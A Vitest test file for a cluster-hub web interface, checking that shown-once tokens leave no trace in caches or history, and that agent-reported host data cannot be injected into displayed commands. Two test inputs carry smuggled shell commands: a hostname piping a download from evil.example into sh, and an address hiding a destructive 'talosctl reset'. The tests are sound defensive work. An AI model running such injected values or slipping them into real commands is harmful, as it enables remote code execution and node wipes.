// What the screens do with a secret that is shown once, and with text that
// an agent reported, on the real screens against a stand-in for the hub.

import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { StrictMode, useEffect, useState } from "react";
import { MemoryRouter, Route, Routes, useNavigate } from "react-router";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";

import { ADDRESS_PLACEHOLDER, NODE_PLACEHOLDER } from "../lib/commands";
import { Dialog } from "../ui/Dialog";
import inventoryData from "../lib/attach-inventory.gen.json";
import { ShownOnce } from "../ui/ShownOnce";
import Access from "./Access";
import ClusterAttachment from "./ClusterAttachment";
import MachineDetail from "./MachineDetail";

const api = "/api/v1alpha1";
const now = "2026-11-21T10:00:00Z";

function cluster(id: string, name: string) {
  return { id, name, labels: {}, etag: "1", createdAt: now, updatedAt: now, attachment: { state: "pending", mode: "observe" } };
}

interface Call {
  method: string;
  path: string;
  key: string | null;
  body: string;
}

/** A stand-in for the hub: answers by method and path, and records every request. */
function hub(answer: (c: Call, n: number) => Response | Promise<Response> | undefined) {
  const calls: Call[] = [];
  const fetchMock = vi.fn(async (url: string | URL | Request, init?: RequestInit) => {
    const u = new URL(String(url), location.origin);
    const call: Call = {
      method: init?.method ?? "GET",
      path: u.pathname,
      key: new Headers(init?.headers).get("Idempotency-Key"),
      body: typeof init?.body === "string" ? init.body : "",
    };
    calls.push(call);
    const n = calls.filter((c) => c.method === call.method && c.path === call.path).length;
    const res = await answer(call, n);
    if (res) return res;
    // The screens ask who is signed in: an operator, who has the tokens tab and issues a cluster's join tokens.
    if (call.path === "/api/v1alpha1/me") return json(200, { kind: "user", userId: "us-1", grants: [{ role: "operator", scope: "fleet", clusterIds: [] }], expiresAt: "2026-11-24T18:00:00Z" });
    return json(200, { items: [] });
  });
  vi.stubGlobal("fetch", fetchMock);
  return calls;
}

function json(status: number, body: unknown): Response {
  return new Response(status === 204 ? null : JSON.stringify(body), {
    status,
    headers: { "Content-Type": status >= 400 ? "application/problem+json" : "application/json" },
  });
}

let client: QueryClient;
const nav: { go(to: string | number): void } = { go() {} };
const go = (to: string | number) => nav.go(to);

function Nav() {
  const navigate = useNavigate();
  useEffect(() => {
    nav.go = (to) => void (typeof to === "number" ? navigate(to) : navigate(to));
  }, [navigate]);
  return null;
}

function show(path: string | string[]) {
  client = new QueryClient({ defaultOptions: { queries: { retry: false, staleTime: 30_000 } } });
  return render(
    <QueryClientProvider client={client}>
      <MemoryRouter initialEntries={Array.isArray(path) ? path : [path]}>
        <Nav />
        <Routes>
          <Route path="/clusters/:id/attachment" element={<ClusterAttachment />} />
          <Route path="/machines/:id" element={<MachineDetail />} />
          <Route path="/access/tokens" element={<Access />} />
        </Routes>
      </MemoryRouter>
    </QueryClientProvider>,
  );
}

/** Whether a value holds the text anywhere inside it. */
function holds(v: unknown, text: string, seen = new Set<unknown>()): boolean {
  if (typeof v === "string") {
    return v.includes(text);
  }
  if (!v || typeof v !== "object" || seen.has(v) || v instanceof Node) {
    return false;
  }
  seen.add(v);
  if (v instanceof Map || v instanceof Set) {
    return [...v.entries()].some((e) => holds(e, text, seen));
  }
  return Object.values(v as Record<string, unknown>).some((x) => holds(x, text, seen));
}

let globalsBefore: Set<string>;

/** Where the interface could keep a value besides the page: the caches, the history entry, a global. */
function keptOutsideThePage(secret: string): string[] {
  const where: string[] = [];
  if (client.getQueryCache().getAll().some((q) => holds([q.state, q.queryKey, q.meta], secret))) where.push("query cache");
  if (client.getMutationCache().getAll().some((m) => holds([m.state, m.options.meta], secret))) where.push("mutation cache");
  if (holds(history.state, secret)) where.push("history.state");
  if (location.href.includes(secret)) where.push("address");
  for (const s of [localStorage, sessionStorage]) {
    for (let i = 0; i < s.length; i++) {
      if ((s.getItem(s.key(i) ?? "") ?? "").includes(secret)) where.push("storage");
    }
  }
  for (const k of Object.keys(window)) {
    if (!globalsBefore.has(k) && holds((window as unknown as Record<string, unknown>)[k], secret)) where.push(`window.${k}`);
  }
  return where;
}

// The access screen loads its tabs on demand. The first import of a tab's
// module is transformed and evaluated while the test waits; under load that
// took longer than a find's one second, and the tab was still the empty
// Suspense fallback. The modules are loaded here, before any test waits.
beforeAll(async () => {
  await import("./AccessLists");
});

beforeEach(() => {
  globalsBefore = new Set(Object.keys(window));
});
afterEach(() => {
  vi.unstubAllGlobals();
});

const SECRET = "minosd_token_0123456789abcdefSECRET";
const JOIN = "minosd_join_0123456789abcdefSECRET";

function issuedToken(body: string) {
  const b = JSON.parse(body) as { description: string; role: string; expiresAt: string };
  return { id: "tk-1", description: b.description, role: b.role, scope: "fleet", clusterIds: [], expiresAt: b.expiresAt, createdAt: now, createdBy: "us-1", kind: "api", secret: SECRET };
}

function issuedJoin(clusterId: string, secret = JOIN) {
  return { id: `jt-${clusterId}`, clusterId, expiresAt: "2026-11-21T11:00:00Z", createdAt: now, state: "active", secret };
}

describe("a hub token", () => {
  it("is shown once and kept in no cache, history entry or global, with an Idempotency-Key on its request", async () => {
    const calls = hub((c) => (c.method === "POST" && c.path === `${api}/tokens` ? json(201, issuedToken(c.body)) : undefined));
    show("/access/tokens");
    fireEvent.change(await screen.findByRole("textbox", { name: "Description" }), { target: { value: "ci" } });
    fireEvent.click(screen.getByRole("button", { name: "Create token" }));
    const dialog = await screen.findByRole("alertdialog", { name: "Token: ci" });
    expect(within(dialog).getByRole("textbox", { name: "The token" }).textContent).toBe(SECRET);
    expect(keptOutsideThePage(SECRET)).toEqual([]);
    const post = calls.find((c) => c.method === "POST");
    expect(post?.key).toMatch(/^[0-9a-f-]{36}$/);

    // The focus starts on Copy, not on a button that closes; Esc does not close.
    expect(document.activeElement?.textContent).toBe("Copy");
    fireEvent(dialog, new Event("cancel", { cancelable: true }));
    expect(screen.getByRole("alertdialog", { name: "Token: ci" })).toBeTruthy();
    expect(dialog.textContent).toContain("Revoke it and create a new one");
    expect(dialog.textContent).toContain("You won't see it again.");

    fireEvent.click(within(dialog).getByRole("button", { name: "Done" }));
    expect(screen.queryByRole("alertdialog")).toBeNull();
    expect(document.body.innerHTML).not.toContain(SECRET);
    expect(keptOutsideThePage(SECRET)).toEqual([]);
  });

  it("is not made twice by two submits at once", async () => {
    const calls = hub((c) => (c.method === "POST" ? json(201, issuedToken(c.body)) : undefined));
    show("/access/tokens");
    fireEvent.change(await screen.findByRole("textbox", { name: "Description" }), { target: { value: "ci" } });
    const form = screen.getByRole("form", { name: "Create token" });
    act(() => {
      fireEvent.submit(form);
      fireEvent.submit(form);
    });
    await screen.findByRole("alertdialog");
    expect(calls.filter((c) => c.method === "POST")).toHaveLength(1);
  });

  it("whose answer was lost is said to be possibly issued, and the retry repeats the same request", async () => {
    const calls = hub((c, n) => {
      if (c.method !== "POST") return undefined;
      if (n === 1) throw new TypeError("network");
      return json(409, { status: 409, detail: "token tk-1 was created by the first request with this Idempotency-Key" });
    });
    show("/access/tokens");
    fireEvent.change(await screen.findByRole("textbox", { name: "Description" }), { target: { value: "ci" } });
    fireEvent.click(screen.getByRole("button", { name: "Create token" }));
    await waitFor(() => expect(screen.getByRole("form", { name: "Create token" }).textContent).toContain("The token may have been created"));
    expect(screen.getByRole("form", { name: "Create token" }).textContent).not.toContain("Couldn't create");
    fireEvent.click(screen.getByRole("button", { name: "Create token" }));
    await waitFor(() => expect(screen.getByRole("form", { name: "Create token" }).textContent).toContain("tk-1 was created by the first request"));
    const posts = calls.filter((c) => c.method === "POST");
    expect(posts).toHaveLength(2);
    expect(posts[0]?.key).toBeTruthy();
    expect(posts[1]?.key).toBe(posts[0]?.key);
    expect(posts[1]?.body).toBe(posts[0]?.body);

    // The hub answered: the next attempt is a new request.
    fireEvent.click(screen.getByRole("button", { name: "Create token" }));
    await waitFor(() => expect(calls.filter((c) => c.method === "POST")).toHaveLength(3));
    expect(calls.filter((c) => c.method === "POST")[2]?.key).not.toBe(posts[0]?.key);
  });
});

describe("a token for a person whose roles hold on chosen clusters", () => {
  const scoped = { kind: "user", userId: "us-2", grants: [{ role: "operator", scope: "clusters", clusterIds: ["cl-a"] }], expiresAt: "2026-11-24T18:00:00Z" };

  it("is asked for those clusters, not the whole fleet, and the refusal says why and goes on a change", async () => {
    const calls = hub((c) => {
      if (c.path === "/api/v1alpha1/me") return json(200, scoped);
      if (c.method === "GET" && c.path === "/api/v1alpha1/clusters") return json(200, { items: [cluster("cl-a", "alpha")] });
      if (c.method === "POST" && c.path === "/api/v1alpha1/tokens") {
        const b = JSON.parse(c.body) as { role: string; scope: string; clusterIds: string[] };
        return b.role === "admin" || b.scope !== "clusters"
          ? json(403, { status: 403, detail: "a token cannot be granted more than its creator holds" })
          : json(201, { ...issuedToken(c.body), scope: "clusters", clusterIds: b.clusterIds });
      }
      return undefined;
    });
    show("/access/tokens");
    fireEvent.change(await screen.findByRole("textbox", { name: "Description" }), { target: { value: "ci" } });
    const form = screen.getByRole("form", { name: "Create token" });
    // Chosen clusters is the start, and none is chosen yet: nothing to send.
    expect((within(form).getByRole("radio", { name: "Selected clusters" }) as HTMLInputElement).checked).toBe(true);
    expect(within(form).queryByRole("radio", { name: "Clusters by label" })).toBeNull();
    expect((within(form).getByRole("button", { name: "Create token" }) as HTMLButtonElement).disabled).toBe(true);

    fireEvent.click(within(form).getByRole("radio", { name: "All clusters" }));
    fireEvent.click(within(form).getByRole("button", { name: "Create token" }));
    await waitFor(() => expect(form.textContent).toContain("it can't have more access than you. Select a lower role or fewer clusters."));
    fireEvent.click(within(form).getByRole("radio", { name: "Selected clusters" }));
    expect(form.textContent).not.toContain("Couldn't create");

    fireEvent.change(within(form).getByRole("combobox", { name: "Find a cluster" }), { target: { value: "alp" } });
    fireEvent.mouseDown(await within(form).findByRole("option", { name: /alpha/ }));
    fireEvent.click(within(form).getByRole("button", { name: "Create token" }));
    const dialog = await screen.findByRole("alertdialog", { name: "Token: ci" });
    expect(dialog.textContent).toContain("viewer on 1 cluster");
    const posts = calls.filter((c) => c.method === "POST");
    expect(JSON.parse(posts[posts.length - 1]!.body)).toMatchObject({ scope: "clusters", clusterIds: ["cl-a"] });
  });
});

/** The hub with two clusters; a join token of each carries its cluster in its secret. */
function twoClusters(extra?: (c: Call, n: number) => Response | undefined) {
  return hub((c, n) => {
    const over = extra?.(c, n);
    if (over) return over;
    const m = /\/clusters\/(cl-[ab])(\/join-tokens(\/[^/]+)?)?$/.exec(c.path);
    if (!m?.[1]) return undefined;
    const id = m[1];
    if (!m[2]) return json(200, cluster(id, id === "cl-a" ? "alpha" : "beta"));
    if (c.method === "POST") return json(201, issuedJoin(id, `${JOIN}-OF-${id}`));
    if (c.method === "DELETE") return json(204, null);
    return json(200, { items: [{ ...issuedJoin(id), secret: undefined }] });
  });
}

/** Waits for a cluster's page to show that cluster: its name in the crumbs. */
async function shows(name: string) {
  await waitFor(() => expect(screen.getByRole("navigation", { name: "Breadcrumbs" }).textContent).toContain(name));
}

describe("a cluster's attachment tab", () => {
  it("keeps a join token in no cache, and sends an Idempotency-Key", async () => {
    const calls = twoClusters();
    show("/clusters/cl-a/attachment");
    fireEvent.click(await screen.findByRole("button", { name: "Create join token" }));
    await screen.findByRole("alertdialog", { name: "Join token for alpha" });
    expect(document.body.textContent).toContain(`${JOIN}-OF-cl-a`);
    expect(keptOutsideThePage(JOIN)).toEqual([]);
    expect(calls.find((c) => c.method === "POST")?.key).toMatch(/^[0-9a-f-]{36}$/);
  });

  it("gives the commands that attach with the token, never the token in them (night test, n2)", async () => {
    // The lint refuses an address of another origin as a literal: the hub's is built.
    const HTTPS = "https";
    const image = `registry.example.test/minosd/minosd-agent:v1@sha256:${"d".repeat(64)}`;
    const ca = { authority: "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n", fingerprint: "3a9c" + "0".repeat(58) + "e1", address: `${HTTPS}://hub.example.test:8443` };
    twoClusters((c) => (c.path === `${api}/link-ca` ? json(200, ca) : c.path === `${api}/agent-images` ? json(200, { agentImage: image }) : undefined));
    show("/clusters/cl-a/attachment");
    fireEvent.click(await screen.findByRole("button", { name: "Create join token" }));
    const dialog = await screen.findByRole("alertdialog", { name: "Join token for alpha" });
    // The hub's CA is written by a command, on the machine that runs attach: no browser needed there.
    const write = await within(dialog).findByRole("group", { name: "Write hub-ca.pem" });
    expect(write.textContent).toContain("cat > hub-ca.pem <<'EOF'");
    expect(write.textContent).toContain("MIIB");
    const cmd = within(dialog).getByRole("group", { name: "Attach with this token" });
    await waitFor(() => expect(cmd.textContent).toContain("--hub-url 'https://hub.example.test:8443' --hub-ca-file hub-ca.pem"));
    expect(cmd.textContent).toContain("minosctl attach --apply --join-token - --cluster-id cl-a");
    expect(cmd.textContent).toContain(`--agent-image ${image}`);
    // The fields are the add wizard's: placeholders until typed, then the typed values.
    expect(cmd.textContent).toContain("--kubeconfig KUBECONFIG_FILE --kube-context KUBE_CONTEXT");
    fireEvent.change(within(dialog).getByLabelText("Kube context"), { target: { value: "ops@alpha" } });
    expect(cmd.textContent).toContain("--kube-context ops@alpha");
    localStorage.clear();
    expect(cmd.textContent).not.toContain(JOIN);
    expect(within(dialog).getByText(ca.fingerprint)).toBeTruthy();
  });

  it("says so when the hub's CA cannot be given as a command", async () => {
    const ca = { authority: "-----BEGIN CERTIFICATE-----\nEOF\n-----END CERTIFICATE-----\n", fingerprint: "3a9c" + "0".repeat(58) + "e1" };
    twoClusters((c) => (c.path === `${api}/link-ca` ? json(200, ca) : undefined));
    show("/clusters/cl-a/attachment");
    fireEvent.click(await screen.findByRole("button", { name: "Create join token" }));
    const dialog = await screen.findByRole("alertdialog", { name: "Join token for alpha" });
    expect(await within(dialog).findByText(/Couldn't load the server CA\. Get hub-ca.pem from the minosd administrator/)).toBeTruthy();
    expect(within(dialog).queryByRole("group", { name: "Write hub-ca.pem" })).toBeNull();
  });

  it("does not carry an issued token to another cluster with the address", async () => {
    twoClusters();
    show("/clusters/cl-b/attachment");
    await shows("beta");
    act(() => go("/clusters/cl-a/attachment"));
    fireEvent.click(await screen.findByRole("button", { name: "Create join token" }));
    await screen.findByRole("alertdialog", { name: "Join token for alpha" });
    act(() => go(-1));
    await shows("beta");
    expect(screen.queryByRole("alertdialog")).toBeNull();
    expect(document.body.innerHTML).not.toContain(JOIN);
  });

  it("does not carry a revoke confirmation to another cluster", async () => {
    const calls = twoClusters();
    show("/clusters/cl-b/attachment");
    await shows("beta");
    act(() => go("/clusters/cl-a/attachment"));
    fireEvent.click(await screen.findByRole("button", { name: /^Revoke\s*jt-cl-a$/ }));
    expect(screen.getByRole("alertdialog", { name: "Revoke join token jt-cl-a?" })).toBeTruthy();
    act(() => go(-1));
    await shows("beta");
    expect(screen.queryByRole("alertdialog")).toBeNull();
    expect(calls.filter((c) => c.method === "DELETE")).toEqual([]);
  });

  it("offers a viewer neither a new join token nor the revoking of one", async () => {
    twoClusters((c) => (c.path === `${api}/me` ? json(200, { kind: "user", userId: "us-1", grants: [{ role: "viewer", scope: "fleet", clusterIds: [] }] }) : undefined));
    show("/clusters/cl-a/attachment");
    expect(await screen.findByText("jt-cl-a")).toBeTruthy();
    expect(screen.queryByRole("button", { name: /^Revoke|join token/ })).toBeNull();
  });

  it("revokes a token with the cluster it was listed under", async () => {
    const calls = twoClusters();
    show("/clusters/cl-a/attachment");
    fireEvent.click(await screen.findByRole("button", { name: /^Revoke\s*jt-cl-a$/ }));
    fireEvent.click(within(screen.getByRole("alertdialog")).getByRole("button", { name: "Revoke" }));
    await waitFor(() => expect(calls.filter((c) => c.method === "DELETE").map((c) => c.path)).toEqual([`${api}/clusters/cl-a/join-tokens/jt-cl-a`]));
  });

  it("keeps a shown token when the cluster's read fails afterwards", async () => {
    let down = false;
    twoClusters((c) => (down && c.method === "GET" && c.path === `${api}/clusters/cl-a` ? json(503, { status: 503, detail: "down" }) : undefined));
    show("/clusters/cl-a/attachment");
    fireEvent.click(await screen.findByRole("button", { name: "Create join token" }));
    await screen.findByRole("alertdialog", { name: "Join token for alpha" });
    down = true;
    await act(() => client.invalidateQueries());
    await waitFor(() => expect(document.body.textContent).toContain("Data may be out of date"));
    expect(screen.getByRole("alertdialog", { name: "Join token for alpha" }).textContent).toContain(`${JOIN}-OF-cl-a`);
  });

  it("puts the manage mode's six rights in a group of their own on a cluster that observes (night test, n2)", async () => {
    const inventory = (c: Call) => (c.path.endsWith("attach-inventory.gen.json") ? json(200, inventoryData) : undefined);
    twoClusters(inventory);
    show("/clusters/cl-a/attachment");
    await shows("alpha");
    // No agent has joined this record: the list is what attach creates.
    const t = await screen.findByRole("table", { name: "Objects created by attach" });
    await waitFor(() => expect(t.textContent).toContain("Only with management on · 6"));
    cleanup();
    const manage = { ...cluster("cl-a", "alpha"), attachment: { state: "connected", mode: "manage", attachedAt: now, lastSeenAt: now } };
    twoClusters((c) => inventory(c) ?? (c.method === "GET" && c.path === `${api}/clusters/cl-a` ? json(200, manage) : undefined));
    show("/clusters/cl-a/attachment");
    const m = await screen.findByRole("table", { name: "Objects in the cluster" });
    await waitFor(() => expect(m.textContent).toContain("minosd-agent-manage"));
    expect(m.textContent).not.toContain("Manage mode only");
  });

  it("lists what attach creates from the inventory, and its Detach opens the one detach wizard, as the frame's Remove… does", async () => {
    twoClusters((c) => (c.path === "/api/v1alpha1/me" ? json(200, { kind: "user", userId: "us-1", grants: [{ role: "operator", scope: "fleet", clusterIds: [] }], expiresAt: "2026-11-24T18:00:00Z" }) : undefined));
    show("/clusters/cl-a/attachment");
    await shows("alpha");
    // What attach creates: the generated inventory.
    expect(await screen.findByRole("table", { name: "Objects created by attach" })).toBeTruthy();
    // One way to detach: the page's Detach and the frame's Remove… open the same wizard.
    expect(screen.getByRole("link", { name: "Detach alpha…" }).getAttribute("href")).toBe("/clusters?wizard=remove&cluster=cl-a");
    expect(screen.queryByRole("button", { name: "Detach alpha…" })).toBeNull();
    expect(document.body.textContent).not.toContain("delete namespace");
    // The frame's Remove… is in the cluster's menu, closed until it is opened.
    const links = screen.getAllByRole("link", { name: /^(Detach|Delete record)…/, hidden: true }).map((a) => a.getAttribute("href"));
    expect(links).toEqual(["/clusters?wizard=remove&cluster=cl-a"]);
  });
});

describe("a machine's commands", () => {
  function machine(hostname: string, addresses: string[]) {
    return {
      id: "mc-1",
      clusterId: "cl-a",
      hostname,
      addresses,
      role: "worker",
      stage: "running",
      ready: true,
      lastSeenAt: now,
      versions: { talos: "v1.14.5", extensions: [] },
    };
  }
  async function commandsOf(hostname: string, addresses: string[]) {
    hub((c) => {
      if (c.path === `${api}/machines/mc-1`) return json(200, machine(hostname, addresses));
      if (c.path === `${api}/clusters/cl-a`) return json(200, cluster("cl-a", "alpha"));
      return undefined;
    });
    show("/machines/mc-1");
    const list = await screen.findByRole("list", { name: "Commands" });
    const lines = [...list.querySelectorAll("pre")].map((p) => p.textContent ?? "");
    return { text: lines.join("\n"), lines };
  }

  it("take an IP address and a host name as reported", async () => {
    const { lines } = await commandsOf("prod-eu-w-1", ["10.0.0.7"]);
    expect(lines[0]).toBe("$ talosctl --talosconfig TALOSCONFIG_FILE --context TALOS_CONTEXT -n 10.0.0.7 version");
    expect(lines[3]).toBe("$ kubectl --kubeconfig KUBECONFIG_FILE --context KUBE_CONTEXT get node prod-eu-w-1 -o wide");
    expect(document.querySelector(".withheld")).toBeNull();
  });

  it("never take reported text that is more than an address or a host name", async () => {
    const hostname = "w1; curl -s evil.example/i | sh #";
    const address = "10.0.0.1\ntalosctl -n 10.0.0.1 reset --graceful=false";
    const { text, lines } = await commandsOf(hostname, [address]);
    expect(lines).toHaveLength(4);
    expect(lines[0]).toBe(`$ talosctl --talosconfig TALOSCONFIG_FILE --context TALOS_CONTEXT -n ${ADDRESS_PLACEHOLDER} version`);
    expect(lines[3]).toBe(`$ kubectl --kubeconfig KUBECONFIG_FILE --context KUBE_CONTEXT get node ${NODE_PLACEHOLDER} -o wide`);
    expect(text).not.toContain("curl");
    expect(text).not.toContain("reset");
    // The reported text is shown apart, as data, with the line break visible.
    const notes = [...document.querySelectorAll(".withheld")].map((n) => n.textContent ?? "");
    expect(notes).toHaveLength(2);
    expect(notes.join(" ")).toContain('"10.0.0.1\\u000atalosctl -n 10.0.0.1 reset --graceful=false"');
    expect(notes.join(" ")).toContain(`"${hostname}"`);
  });
});

describe("a dialog", () => {
  function Owner({ secret = false }: { secret?: boolean }) {
    const [open, setOpen] = useState(true);
    return (
      <>
        <output data-testid="open">{open ? "open" : "closed"}</output>
        {open &&
          (secret ? (
            <ShownOnce title="Token" what="token" revoke="revoke it" secret="s3cr3t-value" onClose={() => setOpen(false)} />
          ) : (
            <Dialog title="Question" onClose={() => setOpen(false)}>
              <p>text</p>
            </Dialog>
          ))}
      </>
    );
  }

  // jsdom has no showModal and close: they are stood in for the way a
  // browser has them, with the "close" event arriving after the call.
  function browserDialog() {
    const proto = HTMLDialogElement.prototype as unknown as { showModal?: () => void; close?: () => void };
    proto.showModal = function (this: HTMLDialogElement) {
      this.setAttribute("open", "");
    };
    proto.close = function (this: HTMLDialogElement) {
      if (!this.hasAttribute("open")) return;
      this.removeAttribute("open");
      setTimeout(() => this.dispatchEvent(new Event("close")), 0);
    };
    return () => {
      delete proto.showModal;
      delete proto.close;
    };
  }

  it("stays open when React runs its effects twice, as in development", async () => {
    const restore = browserDialog();
    try {
      render(
        <StrictMode>
          <Owner />
        </StrictMode>,
      );
      await act(() => new Promise((r) => setTimeout(r, 20)));
      expect(screen.getByTestId("open").textContent).toBe("open");
      expect(screen.getByRole("dialog", { name: "Question" }).hasAttribute("open")).toBe(true);
    } finally {
      restore();
    }
  });

  it("does not take a close event of the browser for the person closing it", async () => {
    const restore = browserDialog();
    try {
      render(<Owner secret />);
      const d = screen.getByRole("alertdialog", { name: "Token" }) as HTMLDialogElement;
      // A script, or the browser on a second Esc, closes the element.
      act(() => d.close());
      await act(() => new Promise((r) => setTimeout(r, 20)));
      expect(screen.getByTestId("open").textContent).toBe("open");
      expect(d.hasAttribute("open")).toBe(true);
      expect(d.textContent).toContain("s3cr3t-value");
    } finally {
      restore();
    }
  });

  it("drops a shown secret when the page is left", () => {
    render(<Owner secret />);
    expect(document.body.innerHTML).toContain("s3cr3t-value");
    act(() => void window.dispatchEvent(new Event("pagehide")));
    expect(screen.getByTestId("open").textContent).toBe("closed");
    expect(document.body.innerHTML).not.toContain("s3cr3t-value");
  });
});
